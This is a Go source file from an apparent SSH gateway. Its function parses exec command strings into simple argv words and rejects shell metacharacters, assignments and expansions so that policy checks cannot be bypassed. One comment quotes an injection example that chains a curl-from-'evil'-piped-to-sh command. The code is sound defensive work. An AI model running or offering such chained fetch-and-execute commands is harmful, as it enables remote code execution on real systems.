package gateway

import (
	"strings"
	"unicode/utf8"
)

// maxSSHCommand bounds a command line. A longer one is refused before policy.
const maxSSHCommand = 16 << 10

// simpleArgv splits an exec command into the words a POSIX shell would run, and
// reports false when the command is anything but one simple command. The remote
// end hands the string to the user's login shell with -c, so a prefix test on
// the raw string would also allow "xcrun simctl list; curl evil | sh". Policy
// therefore reads these words, and a command that is not simple has none.
//
// A word is made of bare characters from a small safe set and single-quoted
// runs. Everything a shell treats specially is outside the set, so that bash,
// zsh and sh all read the same words: expansion ($ ` ~ * ? [ ] { }), command
// separators and redirection (; & | < > ( ) newline), escapes and double
// quotes (\ "), history and comments (! #), and glob qualifiers (^). Inside
// single quotes only the single quote, a backslash (fish reads escapes there),
// an exclamation mark (tcsh expands history there) and control characters are
// refused. A first word with = would be a variable assignment, and a word
// that starts with = or % can be expanded by zsh, so those are refused too.
func simpleArgv(command string) ([]string, bool) {
	if command == "" || len(command) > maxSSHCommand || !utf8.ValidString(command) {
		return nil, false
	}
	var words []string
	var word strings.Builder
	inWord, quoted := false, false
	flush := func() {
		if inWord {
			words = append(words, word.String())
			word.Reset()
			inWord = false
		}
	}
	for _, r := range command {
		if quoted {
			switch {
			case r == '\'':
				quoted = false
			case r == '\\' || r == '!' || r < 0x20 || r == 0x7f:
				return nil, false
			default:
				word.WriteRune(r)
			}
			continue
		}
		switch {
		case r == ' ' || r == '\t':
			flush()
		case r == '\'':
			quoted, inWord = true, true
		case bareRune(r):
			if !inWord && (r == '=' || r == '%') {
				return nil, false
			}
			inWord = true
			word.WriteRune(r)
		default:
			return nil, false
		}
	}
	if quoted {
		return nil, false
	}
	flush()
	if len(words) == 0 || strings.Contains(words[0], "=") {
		return nil, false
	}
	return words, true
}

func bareRune(r rune) bool {
	switch {
	case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9':
		return true
	}
	return strings.ContainsRune("_-./:,@%+=", r)
}
